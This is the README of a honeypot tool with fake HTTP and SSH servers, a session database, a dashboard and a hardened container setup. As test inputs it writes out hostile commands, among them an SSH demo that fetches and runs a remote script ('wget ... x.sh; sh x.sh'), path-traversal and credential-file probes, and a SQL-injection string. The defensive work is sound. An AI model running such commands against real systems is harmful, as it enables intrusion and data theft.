# honeytrap

A honeypot: a server that nobody should use. It has no real service and no real data, so everybody
who connects to it is worth a look. honeytrap records who came, and what they sent.

There are three traps: `http`, a false web server, `ssh`, a false SSH server, and `silent`,
an open port that never answers. All traps use the same core: the limits and the event log on this page. Other
commands put the log into a database, and show who was here, in the terminal or [in a browser](#the-dashboard).

If you want to open it for others, use [the container](#in-a-container), and read the [legal notes](#legal-notes) first.

```console
$ honeytrap run --log events.jsonl --http 8080 --ssh 2222 --tcp 2323
honeytrap: http trap on 127.0.0.1 port 8080
honeytrap: ssh trap on 127.0.0.1 port 2222
honeytrap: silent trap on 127.0.0.1 port 2323
```

## The HTTP trap

Programs that search for open servers often ask for `/.env`. In this file, web applications keep their
passwords. Here it exists, and the password in it is false:

```console
$ curl -s --interface 127.0.0.2 http://127.0.0.1:8080/.env | head -4
APP_ENV=production
DB_HOST=127.0.0.1
DB_DATABASE=shop
DB_USERNAME=shop
```

The fifth line is `DB_PASSWORD`. The client reads the file again, and the password is the same. Then another
address tries two passwords on the login page, and one more sends an attack. The log has all of it. The
last two values are the password that the client sent, and the false one that it got:

```console
$ jq -ac 'select(.event == "request") | [.source, .kind, .target, .status, .password, .bait]' events.jsonl
["127.0.0.2","env","/.env",200,null,"2426726babbf1219"]
["127.0.0.2","env","/.env",200,null,"2426726babbf1219"]
["127.0.0.3","login","/login",403,"wrong",null]
["127.0.0.3","login","/login",403,"2426726babbf1219",null]
["127.0.0.1","traversal","/cgi-bin/.%2e/.%2e/bin/sh",404,null,null]
```

In the fourth line, 127.0.0.3 sends the password that only 127.0.0.2 has seen. **Every address gets another
one**, so these two belong together. Nobody could see this from the addresses alone. A command that finds it:

```console
$ jq -sac '(map(select(.bait) | {(.bait): .source}) | add) as $given | .[]
    | select(.password | in($given)?) | {given_to: $given[.password], used_by: .source}' events.jsonl
{"given_to":"127.0.0.2","used_by":"127.0.0.3"}
```

**Nothing that a client sends is executed, opened, or sent back.** All answers are written in
`decoys.py`, and a request can only choose one of them. These pages exist: `/`, `/login`, `/admin`,
`/wp-login.php`, `/phpmyadmin`, `/manager/html`, `/robots.txt`, `/.git/HEAD`, `/.git/config` and `/.env`. All
others are a 404. A login always fails.

The `kind` says what a request wants. It is found with simple words in the address (`PROBES` in
`decoys.py`). It is only for the log, and it does not say if the attack would work:

| `kind` | Examples |
|---|---|
| `env` | `/.env`, `/api/.env.production` |
| `git` | `/.git/config`. With this folder, somebody can download the source code |
| `secrets` | `/.aws/credentials`, `/id_rsa`, `/wp-config.php` |
| `backup` | `/shop.sql`, `/site.zip`, `/index.php.old` |
| `traversal` | `/?file=../../etc/passwd`, also with the dots encoded once or twice |
| `exploit` | `/vendor/phpunit/eval-stdin.php`, `/cgi-bin/`, `/shell?cd+/tmp` |
| `wordpress` | `/wp-login.php`, `/xmlrpc.php` |
| `database` | `/phpmyadmin/`, `/adminer.php` |
| `tomcat` | `/manager/html`. It asks for a password with HTTP Basic |
| `router` | `/HNAP1`, `/boaform/admin/formLogin` |
| `server` | `/server-status`, `/actuator/env`, `/solr` |
| `login` | `/login`, `/admin`, `/signin` |
| `crawler` | `/robots.txt`, `/favicon.ico` |
| `proxy` | `CONNECT example.com:443`. The client wants to reach others through us |
| `home` | `/` |
| `other` | HTTP, but none of these |
| `malformed` | Not HTTP: TLS, Remote Desktop, or `GET` without a `/` |

## The SSH trap

It looks like Ubuntu, and one login is right: `root` with the password `123456`. After it comes a shell that is
not real. Everything else is refused. All logins and all commands are recorded:

```console
$ sshpass -p 123456 ssh -p 2222 root@127.0.0.1 'uname -a; nproc; cd /tmp && wget http://192.0.2.9/x.sh; sh x.sh'
Linux web01 6.8.0-45-generic #45-Ubuntu SMP PREEMPT_DYNAMIC Fri Aug 30 12:02:04 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux
2
```

Nothing was downloaded, and nothing was started. This is the log of one test with several addresses. One client
wanted to send mail through this computer, and one had a terminal:

```console
$ jq -ac 'select(.event == "login") | [.source, .username, .password, .accepted]' events.jsonl
["127.0.0.3","shop","c8b6c823...",false]
["127.0.0.4","root","admin",false]
["127.0.0.4","root","123456",true]
["127.0.0.4","root","123456",true]
["127.0.0.5","root","123456",true]
$ jq -ac 'select(.event == "command") | [.source, .kind, .command]' events.jsonl
["127.0.0.4","exec","uname -a; nproc; cd /tmp && wget http://192.0.2.9/x.sh; sh x.sh"]
["127.0.0.5","shell","whoami"]
["127.0.0.5","shell","free -m"]
["127.0.0.5","shell","history -c"]
["127.0.0.5","shell","exit"]
$ jq -ac 'select(.event == "forward") | [.source, .kind, .host, .port]' events.jsonl
["127.0.0.4","connect","mail.example.com",25]
```

The first line is the interesting one. This password (I made it shorter here) was only in the `/.env` of the
HTTP trap, and only 127.0.0.2 has seen it. The same `jq` command as above finds it:

```console
{"given_to":"127.0.0.2","used_by":"127.0.0.3"}
```

**There is no real shell.** `shell.py` has a table with 14 commands and their answers. A command is only a key in this
table. What is not in it, such as `wget`, gets no answer, and this looks like success. So a program goes on and
shows its next step. No text of the client comes back, with one exception: in a terminal, a person must see
what they type. There, control characters are shown as `^[`, and never sent back as they are.

**The encryption is not mine.** [asyncssh](https://asyncssh.readthedocs.io) does the protocol, because nobody should
write this alone. But it is a big program that is made to be useful, and a honeypot wants the opposite.
So some things are switched off:

| Switched off | Why |
|---|---|
| Tunnels (`ssh -L`, `-R`, `-D`) | Or attackers reach others through this computer, and the victim sees our address |
| Forwarding of the agent and of X11 | Both open a socket here. For the agent, asyncssh allows it if you say nothing |
| `sftp` and `scp` | No file of an attacker is saved |
| Compression | 16 KB can be 16 MB after it is unpacked. Then no limit would help |
| Slow keys (group 16 and 18) | While one client gets its key, all others wait. Group 18 needs 7 times longer |
| Its line editor | It loses a line that is not finished when the client leaves |

## The silent trap

Many programs speak first, so even a port that says nothing learns a lot. In another run, I used
`curl`, `ssh`, a client that sends a false log line and codes for the terminal, and `nmap -sV`, which asks
"what are you?" in many languages. `nmap` tried 46 times. Some of the 49 results:

```console
$ jq -ac 'select(.event == "data") | .data[:60]' events.jsonl
"SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20\r\n"
"root\n{\"event\": \"stopped\"}\n\u001b[2J\u00c2\u009b2J"
"GET /nice%20ports%2C/Tri%6Eity.txt%2ebak HTTP/1.0\r\n\r\n"
"\u0003\u0000\u0000*%\u00e0\u0000\u0000\u0000\u0000\u0000Cookie: mstshash=nmap\r\n\u0001\u0000\b\u0000\u0003\u0000\u0000\u0000"
"OPTIONS sip:nm SIP/2.0\r\nVia: SIP/2.0/TCP nm;branch=foo\r\nFrom"
```

The first line tells the version and the system of the client. The second one is still one line, so
the false `stopped` event did not work. The others are a web server, Windows Remote Desktop and
telephony, all asked on the same port within minutes. No honest program does this.

**Read the log with `jq -a`.** Without `-a`, `jq` prints the byte `9b` as it is, and in some
terminals this begins a command. `jq -r` even prints the escape character.

## Who was here?

The log has one line for each thing that happened. This is good for evidence, but one `nmap` with
scripts makes 8,840 of them. So two more commands put the log into a SQLite database, and show one line for each **session**:

```console
$ honeytrap store events.jsonl --db honeytrap.sqlite3
honeytrap: 'events.jsonl': 175 new events
$ honeytrap sessions --db honeytrap.sqlite3
SESSION           STARTED (UTC)        SECONDS  CONNECTIONS  LOGINS  COMMANDS  CLIENT                    TRAPS            TOOLS
3d430f195099c197  2026-12-29 02:05:18        0            6       5         0  192.0.2.12                ssh              libssh
016318fecc698b8d  2026-12-29 02:05:19        0            1       0         0  192.0.2.13                http             curl
4b7634f93bf1b165  2026-12-29 02:05:19        0            2       2         1  192.0.2.14                ssh              openssh
f12511e600b5162f  2026-12-29 02:05:19        2            1       0         0  192.0.2.15                silent           -
14038803e8cfb60c  2026-12-29 02:05:31      162           43       0         0  192.0.2.11                http,silent,ssh  nmap
```

These were five computers in a small network that exists only inside my computer. The first one was `hydra`, the last
one `nmap -sV`.

**A session is everything that one client does, until it is quiet for 30 minutes.** The name of a session is the `id`
of its first connection. With IPv6, a client is a whole network (/64), as for the limits.

`store` reads only what is new. So you can use it again and again, also while the honeypot is running. A log that was
moved or copied is still the same log. **The log is the original**: `store` never changes it, and the database can
be deleted and made again.

The table `events` has each line of the log as it was, so SQL can ask everything. Which passwords were tried most?

```console
$ sqlite3 honeytrap.sqlite3 "SELECT line ->> 'password' AS password, count(*) AS n
    FROM events WHERE event = 'login' GROUP BY 1 ORDER BY n DESC, 1"
123456|2
admin|1
d3a6b1bd...|1
letmein|1
qwerty|1
root|1
```

The third one (I made it shorter here) is the false password from `/.env`. Who had it, and who used it?

```console
$ sqlite3 honeytrap.sqlite3 "SELECT DISTINCT given.line ->> 'source', used.line ->> 'source'
    FROM events AS given JOIN events AS used ON used.line ->> 'password' = given.line ->> 'bait'"
192.0.2.13|192.0.2.14
```

**Be careful with `->>`.** It gives the text as the attacker wrote it, so there can be codes for the terminal in it.
And `sqlite3` shows only the part before a zero byte: the password `abc\u0000hidden` looks like `abc`. `SELECT line` has
neither problem, because the line is still JSON.

### The tools

A tool is found by what it says about itself: the first line of an SSH client, or the `User-Agent` of HTTP. I ran
each of these programs against the honeypot, and took the words from the log:

| Tag | What I ran | What it said |
|---|---|---|
| `nmap` | `nmap` 7.94 with `-sV` and scripts | `Nmap Scripting Engine`, `Nmap-SSH2-Hostkey`. `-sV` does not say its name, but it asks for `/nice%20ports%2C/Tri%6Eity.txt%2ebak` |
| `hydra` | `hydra` 9.5, HTTP | `Mozilla/5.0 (Hydra)` |
| `libssh` | `hydra` 9.5, SSH | `SSH-2.0-libssh_0.10.6` |
| `libssh2` | The script `ssh-brute` of `nmap`, and Python | `SSH-2.0-libssh2_1.11.0` |
| `medusa` | `medusa` 2.2, SSH | `SSH-2.0-MEDUSA_1.0` |
| `nikto` | `nikto` 2.1.5 | `Mozilla/5.00 (Nikto/2.1.5)` |
| `sqlmap` | `sqlmap` 1.10.12 | `sqlmap/1.10.12#pip` |
| `gobuster` | `gobuster` 3.6 | `gobuster/3.6` |
| `ffuf` | `ffuf` 2.1.0 | `Fuzz Faster U Fool v2.1.0-dev` |
| `curl`, `wget` | `curl` 8.5, `wget` 1.21 | `curl/8.5.0`, `Wget/1.21.4` |
| `python` | `requests`, `urllib`, `httpx`, `aiohttp` | `python-requests/2.34.2` and so on |
| `go` | A small program, HTTP and SSH | `Go-http-client/1.1`, `SSH-2.0-Go` |
| `paramiko` | `paramiko` 5.1.0 | `SSH-2.0-paramiko_5.1.0` |
| `putty` | `plink` 0.81 | `SSH-2.0-PuTTY_Release_0.81` |
| `openssh` | `ssh` 9.6 | `SSH-2.0-OpenSSH_9.6p1` |

**A tag is a claim, and not a proof.** Some programs lie. `ncrack` says that it is `OpenSSH_7.1`, so it gets
the wrong tag. `dirb` and the HTTP part of `medusa` say that they are an old Internet Explorer, and get none. `masscan` only
opened the ports and said nothing. If you see `openssh` with 20 logins in a second, do not believe it.

## The dashboard

The same database as web pages, for people:

```console
$ honeytrap dashboard --db honeytrap.sqlite3
honeytrap: open http://127.0.0.1:8000/kX3v.../
```

![The overview: seven clients, a false password that came back, a picture of the last 60 minutes, and lists of passwords, user names and commands. Some of them are HTML with a script, shown as text](docs/dashboard.png)

This is again a small network inside my computer, with `nmap`, `hydra`, `ssh` and `curl`. One client used HTML with
a script as its password, its user name and its command. It stays text. Below this are the web addresses, the tools and the newest
sessions. A click on a session shows all its events.

**The lists count clients first, and only then how often.** An attacker can try one password a million times, but this is
still one client. What two clients tried is always above it.

**What cannot be seen is shown as a code, in another color.** The third password has the character U+202E in it. It turns
the direction of the text, and without the code, it would look like `user password`. And if somebody types the six characters
`\u202e`, they do not have the color.

The pages show what is in the database. For new events, use `honeytrap store` again, and load the page again.

### Who can see it

There are real passwords in the database, so its file has the mode 0600. But a web server on 127.0.0.1 answers
every user and every program on this computer. So the address has a **secret** in it: 32 random bytes, and a new
one after each start. All other addresses are a 404:

```console
$ curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:8000/
404
$ curl -s -D - -o /dev/null http://127.0.0.1:8000/kX3v.../ | tail -n +4
Content-Type: text/html; charset=utf-8
Content-Security-Policy: default-src 'none'; style-src 'sha256-NoqKvC/izRdQSbBDYnJaP4AWbZsiTxY/nELI+UCjtGA='; base-uri 'none'; form-action 'none'; frame-ancestors 'none'
Referrer-Policy: no-referrer
Cache-Control: no-store
Content-Length: 25078
```

The policy says to the browser: run no script, load nothing, and take only the style with this hash. `no-store` means that
the browser does not save the page on the disk.

There is no option for another address. If the honeypot is on a server, use a tunnel from your own computer, and then open
the same address there: `ssh -L 8000:127.0.0.1:8000 you@server`.

## In a container

A honeypot invites attackers. So the question is not only "is there a bug in it?", but also "what can somebody do who
found one?". In this container, the answer is: write into the log, and nothing else. I tested it with Docker 29 and
Compose 5.8 on Linux. It needs Docker 25 or newer.

```console
$ docker compose up --build --detach
$ docker compose ps --format 'table {{.Service}}\t{{.Status}}\t{{.Ports}}'
SERVICE     STATUS                   PORTS
firewall    Up 3 seconds (healthy)   127.0.0.1:2222->2222/tcp, 127.0.0.1:8080->8080/tcp
honeytrap   Up 2 seconds
$ curl -s http://127.0.0.1:8080/.env | head -1
APP_ENV=production
```

| Wall | In `compose.yaml` or `Dockerfile` | Without it |
|---|---|---|
| Not root | `USER 10001:10001` | A way out of the container would begin as root of the whole computer |
| No capabilities | `cap_drop: [ALL]` | Docker leaves 14 special rights of root, for example to change the owner of a file |
| No new rights | `no-new-privileges` | A program such as `su` runs as root, whoever starts it |
| Read-only | `read_only: true`, `ipc: none` | The intruder could change the honeypot, or save tools |
| No way out | `firewall.nft` | The honeypot would attack others, with our address |
| Limits | `mem_limit`, `pids_limit`, `cpus` | The other programs of this computer would get slow |

**Docker has no option for "in, but not out".** With `internal: true`, a network has no way out, but also nobody
from the outside can get in. So there are two containers with **one network**. `firewall` loads one rule: only answers may leave.
`honeytrap` uses the same network, but it has no right to change the rule. This also stops questions about names.
Without that, somebody could hide data in them (this is the DNS tunnel that [netsentry](../06-netsentry) finds).

**The walls are not in the image.** They are in `compose.yaml`, and somebody could start the image without it.
Everything would work, and nobody would notice. So the honeypot looks for itself (`--contained`), before it opens a port:

```console
$ docker run --rm honeytrap-honeytrap
honeytrap: this container is not closed: it has capabilities, or can get them
honeytrap: this container is not closed: a program in it can get more rights than it has (no-new-privileges)
honeytrap: this container is not closed: its filesystem is not read-only
honeytrap: this container is not closed: it can send to 192.0.2.1
honeytrap: this container is not closed: it can send to 127.0.0.11
honeytrap: not started. The README shows how to start it with compose.yaml
```

For the last two, it tries to send one empty UDP packet. 192.0.2.1 is an address for documentation, and 127.0.0.11 is
the container itself, where Docker answers questions about names. If there is a firewall, the system says "not permitted", and nothing leaves.

**The log** is in the volume `honeytrap_log`. Copy it to your own computer, and use the other commands there:

```bash
docker compose cp honeytrap:/log/events.jsonl .
honeytrap store events.jsonl --db honeytrap.sqlite3
docker compose down                # stop it. With --volumes, the log is deleted too
```

Clients from this computer have the address of Docker in the log, such as 172.18.0.1. All others have their real one.

### On a server

1. **Take a computer that has nothing else on it**, and that cannot reach anything of yours. A container is not a
   virtual machine: it uses the same Linux kernel. A bug in the kernel is a way out through all these walls.
2. **Close the way out a second time**, in the firewall of your provider. Then one mistake here is not enough.
3. **First move your own SSH** to another port, with keys only. Try it in a second window, before you close the first one.
4. Write the address and the ports into a file `.env` in this folder. It is in `.gitignore`. Without it, only this
   computer can connect. Then `docker compose up --build --detach`:

   ```bash
   HONEYTRAP_ADDRESS=203.0.113.5
   HONEYTRAP_HTTP=80
   HONEYTRAP_SSH=22
   ```

5. **`ufw` does not protect these ports.** Docker [has its own rules](https://docs.docker.com/engine/network/packet-filtering-firewalls/),
   and they come first. What is published is open.
6. **Protect the evidence.** The intruder is the same user as the honeypot, so he could delete the log. With
   this flag, Linux only allows to add something, and only root of the server can take it away (`chattr -a`):

   ```console
   $ sudo chattr +a "$(docker volume inspect --format '{{.Mountpoint}}' honeytrap_log)/events.jsonl"
   $ docker compose exec honeytrap rm /log/events.jsonl
   rm: cannot remove '/log/events.jsonl': Operation not permitted
   ```

7. **Copy the log often**, and look at it on another computer. The dashboard does not belong on this server.
8. **Update it.** `docker compose build --pull` gets the new Python and Debian, and `docker compose up --detach` uses them.
   The packages are fixed in `requirements.txt`. The first lines there say how to update them.
9. If you think that somebody got in, do not repair it. Copy the log, delete the server and make a new one.

After a restart of Docker, it comes back alone. If the log is full, `docker compose ps` shows `Restarting (3)`.
Then copy it, take the flag away with `chattr -a`, and delete it with `docker compose down --volumes`.

### Legal notes

I am not a lawyer, and the law is different in each country. These are the questions that I would ask before I open it:

- **Am I allowed to?** The network belongs to somebody: the company, the university, the provider. Ask first. Many
  providers have rules about this in their contract.
- **Only watch.** Never use a password from the log anywhere, never scan or attack the client. In many countries this is a crime,
  also if the other one began. And the address is often the computer of a victim.
- **The log has personal data.** In the EU, an IP address can be personal data
  (judgment C-582/14, Breyer, [explained here](https://www.insideprivacy.com/international/cjeu-confirms-dynamic-ip-addresses-to-be-personal-data/)). Then the GDPR
  asks for a reason, a purpose and an end. Protecting a network can be a reason (recital 49). So decide before you start
  when the log is deleted, for example after 30 days, and really do it.
- **Real people make mistakes too.** Somebody can type the real password into the wrong server. Keep the log secret, and do
  not publish it. To show something, use only numbers, or remove addresses, names and passwords.
- **Recording can have its own rules.** Some countries have laws about listening to communication. Here, the honeypot is
  itself the one that is spoken to, but ask if this is enough where you live.
- **If the honeypot attacks others, you have to explain it.** This is why the firewall is not optional.
- **If you find a crime**, keep the original log, write down its SHA-256, and go to the police or the CERT of your country.

## Install and run

Needs Python 3.11 or newer. I tested it on Linux. It should run on macOS too, but not on Windows.
`asyncssh` is the only package it needs, and this one brings `cryptography`. The dashboard needs SQLite 3.38 or newer.
It is a part of Python: `python3 -c "import sqlite3; print(sqlite3.sqlite_version)"`.

```bash
cd projects/07-honeytrap
python3 -m venv .venv && . .venv/bin/activate
pip install -e ".[dev]"

honeytrap run --log events.jsonl --http 8080 --ssh 2222     # stop it with Ctrl+C
curl http://127.0.0.1:8080/.env                             # in a second terminal
ssh -p 2222 root@127.0.0.1                                  # the password is 123456
honeytrap store events.jsonl --db honeytrap.sqlite3
honeytrap sessions --db honeytrap.sqlite3
honeytrap dashboard --db honeytrap.sqlite3                  # open the address that it prints
```

Only your own computer can reach it. To open it for others, use `--host` with an address of this
computer. **Do this only in a network where you are allowed to**, and only on a computer that has
nothing else on it. [The container](#in-a-container) is made for this.

The options of `honeytrap run`:

| Option | Default | Meaning |
|---|---|---|
| `--log FILE` | | Add the events to this file |
| `--http PORT` | | A port for the HTTP trap. Repeat it for more ports |
| `--ssh PORT` | | The same for the SSH trap |
| `--tcp PORT` | | The same for the silent trap. At least one port is necessary |
| `--host ADDRESS` | 127.0.0.1 | An IPv4 or IPv6 address, not a name |
| `--contained` | | Do not start if this is not a closed container. The image always uses it |
| `--max-connections N` | 200 | Clients at the same time |
| `--max-per-address N` | 10 | Of these, from one address |
| `--max-per-minute N` | 60 | New connections from one address |
| `--idle-seconds N` | 30 | End a client that sends nothing |
| `--max-seconds N` | 300 | End every client after this time |
| `--max-bytes N` | 16,384 | Read this much from a client. With SSH, it is a bit different: see "Limits for SSH" |
| `--max-log-mb N` | 1,000 | Stop when the log has this size |

`store`, `sessions` and `dashboard` need `--db FILE`. The dashboard also has `--port PORT`, normally 8000.

| Exit code | Meaning |
|---|---|
| 0 | Everything is fine. For `run` and `dashboard`: stopped with Ctrl+C or SIGTERM |
| 1 | `store`: some lines are no events. All others are stored |
| 2 | Usage error |
| 3 | It did not work. For `run`: it could not start, or it stopped because an event could not be written |

## The event log

| Event | When | Fields |
|---|---|---|
| `started` | All ports are open | `version`, `listeners`, `limits` |
| `connect` | A client comes in | `source_port`, `trap`, `address`, `port` |
| `request` | The HTTP trap has a request, or the client left in the middle of it | See below |
| `login` | Each try to log in with SSH | `username`, `password` or `key`, `accepted`, `agent` |
| `command` | Each command for the SSH trap | `command`, and the `kind`: `exec` (`ssh host id`), `shell` (one line) or `subsystem` (`sftp`) |
| `forward` | A client wants a tunnel | `host`, `port`, and the `kind`: `connect` (`ssh -L`) or `listen` (`ssh -R`) |
| `data` | At the end of a client who sent something | `data` |
| `error` | A trap has a bug | `type`, `function`, `line` |
| `disconnect` | The client is gone | `reason`, `seconds`, `received` (bytes) |
| `status` | Every 60 seconds, also if nothing happens | The numbers below |
| `stopped` | The end | `reason`, and the numbers below |

All events about a client also have the `id` of the connection and the `source`.

A `request` has the `kind`, the `method`, the `target` (the address with everything after `?`), the
`agent` (the program, as it says itself), the `username` and `password` if there are any, the `bait` if
the false password was sent, and the `status` of the answer. `null` means that there was none. Each of
them is cut after 200 characters. This is only for a quick look: `data` always has every byte.

A `command` that ends with `\u0003` was typed in a terminal, and then cancelled with Ctrl+C.

In a `login`, the `agent` is the program of the client, as it says itself. The `key` is only the fingerprint, and a
key is never accepted. But if the same key comes from two addresses, it is the same person.

**With SSH, the event `data` has only the beginning**: the version of the client, and the lists of algorithms that it
knows. They are different for each program. After this, everything is encrypted, and the keys are never
saved. So nobody could read it later, and it would only fill the log.

| `reason` | Who ended the connection |
|---|---|
| `client` | The client closed it |
| `lost` | The network, or a client that did not say goodbye. Port scanners do this |
| `idle`, `time`, `size` | A limit: no new byte, too long, too much |
| `server` | The trap was finished |
| `stopped`, `error` | The honeypot was stopped, or the trap has a bug |

`status` and `stopped` have the number of `open` clients, and what happened since the start:
`accepted`, `refused_full` (no free place), `refused_address` (too many open connections from one
address), `refused_rate` (too many in this minute), `accept_errors` and `trap_errors`.

If the log ends without `stopped`, the program crashed or somebody killed it.

In `data` and `request`, each character is one byte (latin-1), so nothing is lost. In Python,
`event["data"].encode("latin-1")` gives the bytes back.

## How it works

1. **Accept** (`server.py`). One task for each port waits for clients. `_admit` checks the three
   limits for connections. A client that is over a limit is closed at once, and only counted.
2. **Serve.** Every client has its own `asyncio` task. This is one program that takes turns, and not
   200 threads. A client that is slow holds only itself.
3. **Read** (`connection.py`). The trap gets a `Connection` and never the socket. `read()` checks the
   time and the size, and it raises `Ended` when the connection is over. So a new trap cannot
   forget a limit. The `Connection` also keeps every byte, and the server writes them at the end. So
   a trap cannot forget the evidence either, also if it has a bug.
4. **Understand** (`httptrap.py`). It waits for the end of the request and splits it into its parts.
   It writes the `request` first, and answers then.
5. **Answer** (`decoys.py`). `answer_for` looks for the page, and `classify` for the `kind`. These are
   two questions: what is there, and what did they want?
6. **SSH** (`sshtrap.py`). asyncssh wants a socket, but it must not get the one of the client, or it would read
   without a limit. So it gets one end of a `socketpair()`, a cable inside the program. Two small functions
   copy the bytes between the other end and the `Connection`. `Visitor` says who can log in, and `Session` is
   the false shell. The answers are in `shell.py`.
7. **Record** (`eventlog.py`). One event is one line of JSON, and it is written at once.
8. **Stop.** All tasks are in one `TaskGroup`. If the log fails, the task that notices it raises
   `LogFailed`, and the group cancels all others.
9. **Store** (`database.py`). This is another program run, and it only reads the log. It looks up how far it was the
   last time, checks each new line in `parse_line`, and saves it. At the end, it finds the sessions of all
   clients that did something new. `tools.py` and `sessions.py` have the rules, and know nothing about SQL.

10. **Show** (`dashboard.py`). One regular expression has all addresses that exist. `questions.py` asks the database, and
    `webpage.py` makes the page. In it, `tag()` builds every element, and it escapes all text that it did not build itself.
11. **Look at the walls** (`container.py`), only with `--contained`, and before step 1. Linux writes the rights of each program
    into `/proc/self/status`. If something is missing there, or an error is not one of four known ones, this counts as open.

The table `logs` has the position in each log, and it is changed **in the same transaction** as the events. So a
crash cannot come between them: either both are there, or none. The name of a log is the SHA-256 of its first line.

### Limits for SSH

One key that somebody presses is 1 byte, but a packet of 36 bytes. With 16 KB from the network, a person could
press only 390 keys. So there are two limits:

- **The log**: 16,384 characters for all that the client writes, and for all that we answer. Each event costs 50 more.
- **The network**: 4 times `--max-bytes`. This is for the processor, because each packet has to be decrypted.

Both end the connection with `size`. There are 6 tries for a login, as in OpenSSH.

## An attacker against the honeypot

The limits are here because the client is an enemy. I tried these attacks on the running program:

| Attack | Result |
|---|---|
| One byte every half second, for ever (Slowloris) | Never idle, but ended by `--max-seconds`. What it sent is in the log |
| 100,000 bytes at once | The first 16,384 are read and recorded, then closed |
| 300 single bytes | One `data` event, not 300 |
| 2,000,000 connections in a minute from 4 addresses | 480 accepted, all others counted. 24 MB of memory. A quiet client in the middle of a flood was still ended after exactly 30 seconds |
| A new line, a false event and terminal codes in the data | Escaped, still one line |
| 200 clients who send 16,000 bytes and wait | 27 MB of memory. The next client is refused |
| `nmap -sV` | On the silent port, 46 connections, all recorded. On the HTTP port, `nmap` says: `nginx` |
| `hydra`, 8 guesses for the login page and 8 for `/manager/html` | All 16 are in the log, each one once. It found no valid one |
| 480,575 HTTP connections in 20 seconds from 4 addresses | 480 of them answered. 26 MB of memory. Somebody else got the page in less than 1 ms |
| 2,214 requests of the scripts `http-enum` and `http-git` of `nmap` | No error in the trap |
| 1 MB of `"`, `%`, `&` or `\` in one request, with a larger `--max-bytes` | Less than 0.2 seconds, and with the normal 16 KB less than 3 ms |
| `hydra` against SSH, 8 passwords | It found `123456` and stopped. All 6 tries that it made are in the log |
| `nmap -sV` on the SSH port | It says: `OpenSSH 9.6p1 Ubuntu 3ubuntu13.5` |
| `ssh -L`, `-R`, `-A`, `sftp`, `scp` | All refused, and recorded except `-A`. A web server behind the tunnel got no request |
| 310,767 SSH connections in 20 seconds from 4 addresses | 240 of them answered. 51 MB of memory. Somebody else logged in 35 times, and it took 36 ms at most |
| 24,000 damaged SSH connections: changed bytes in the beginning, or false packets after the login | No error in the trap, no file and no connection left open |
| 15,000 keys in one packet | The others wait 8 ms. At first, it was **8.6 seconds** |

And these are for `store` and `sessions`:

| Attack or accident | Result |
|---|---|
| `kill -9` at 45 random moments, while the log grows | At the end, all 195,838 events are there, each one once, in the right order |
| 4 programs store the same log at the same time | One of them stores it. The others wait, and find nothing new |
| A log of 1,000 MB, 4.8 million events from 20,000 addresses | 128 seconds and 48 MB of memory. The database has 1,900 MB. `sessions` needs 6 seconds |
| One address with 612,000 connections, then one more | 2 seconds for the new one |
| `'); DROP TABLE events; --` as a password | It is only a password |
| Half an event, zeros after a power cut, 1,000,000 brackets, a time that does not exist, and 23 more | Each one is counted, and all others are stored |
| A log that was cut or changed, `/etc/passwd` as a log, the database of another program, the two names the wrong way around | Refused, and nothing is changed |

And these are for the dashboard. I tried them in Chromium, on 11 pages with the events of the picture above:

| Attack or accident | Result |
|---|---|
| HTML with a script, as password, user name, command, web address and `User-Agent` | It is text on all pages |
| The same, but I switched the escaping off | The policy stopped 8 scripts, 11 `onerror` and `onload`, 8 pictures and 1 style |
| The same, and the policy off too | The scripts ran, 11 times. So the test is real |
| Another website that even knows the secret | It cannot read the page (CORS), and not show it in a frame (`frame-ancestors`) |
| Another user of the same computer | "Permission denied" for the file, and 404 for the web server |
| 20,000 damaged requests | No error in the program, and no page without the secret |
| 3,000 connections that say nothing | The page still comes at once |
| `POST`, `PUT`, `DELETE` and so on | 501. There is no code for them |
| A database that is locked, broken or deleted | An error page with status 500, and never an empty table |
| `kill -9` in the middle of `store`, then a look at the dashboard | It shows the old numbers. SQLite takes back the half that was written |
| A password with 100 accents on one letter | At first, it pushed the numbers of all other clients out of the picture. Now it is cut |
| A log of 1,000 MB, more than a million sessions | The overview needs 25 to 30 seconds and 52 MB of memory, and a session 2 ms. `store` can work at the same time |

And these are for the container. I was the intruder: I started programs inside the honeypot, with its rights. An
attack that does not work can also be a mistake of mine. So I did the same in a container without the walls:

| Attack from the inside | Without the walls | Here |
|---|---|---|
| Connect to another container, to this computer, and to a client that is connected to us | It works | No answer. The client still gets its pages |
| Send UDP, or `ping` | It works | "Operation not permitted" |
| Ask for a name | It works | No answer |
| Save a file | In `/tmp`, `/dev/shm` and others | Only in `/log` |
| A copy of Python that belongs to root and is setuid | It is root | It is still user 10001 |
| `nft flush ruleset`, to switch the firewall off | | "Operation not permitted" |
| Start 50 programs | It works | It ends at 32 |
| Delete the log | It works | It works too! But not with `chattr +a` |

| Accident or attack from the outside | Result |
|---|---|
| Each of the first five walls taken away, one after the other | The honeypot does not start, and says which one is missing |
| A mistake in `firewall.nft` | The firewall ends, and the honeypot is never started |
| After a restart of Docker, the firewall is 6 seconds late | The honeypot refused to start 6 times. When the rules were there, it started |
| `docker compose restart`, and 3 restarts of Docker | It works again after some seconds. At first, `docker compose restart` ended with an error |
| 445,156 connections in 15 seconds from another address | 120 accepted, in two different minutes, and all others counted. 26 MB of memory |
| A client on another "computer" (a network namespace) | Its real address is in the log. Without `HONEYTRAP_ADDRESS`, it cannot connect |

The flood showed that my first version was too weak. It limited only how many connections are open at
the same time. 4 clients with short connections wrote **250 MB of log in each second**, because an unusual
byte needs 6 characters in JSON (`\u0000`). The log was full after 4 seconds, and then the honeypot
stops. So there is now a limit for new connections in a minute. One address now needs more than 2.5
hours.

`nmap` showed the second mistake. At first, every address with `/admin` or `/login` in it had the login
page, to catch more passwords. `http-enum` found **323 admin folders**, and also Cisco, Citrix and
McAfee, all on one server. Nobody believes this. Now it finds 7 pages.

The third mistake was in the terminal of the SSH trap. It sent each key back in its own packet, and each packet
has to be encrypted. So one client with one packet could stop the whole honeypot for 8.6 seconds, and
again, and again. Now everything that comes together is answered together. A test that failed only on a busy computer
showed me this.

The fourth one was in the SSH trap too. If a client was gone before the first answer, nobody looked at the error of
asyncssh. In 114 of 400 such connections, Python wrote it to standard error, and the log had nothing. I
saw this only because `nmap` did it while I tested the database.

## Security decisions

| Decision | Reason |
|---|---|
| It listens on 127.0.0.1 if you do not say more | Nobody should open a honeypot to the world by accident |
| No log, no honeypot: it stops if an event cannot be written | It would only be an open port, and nobody would notice |
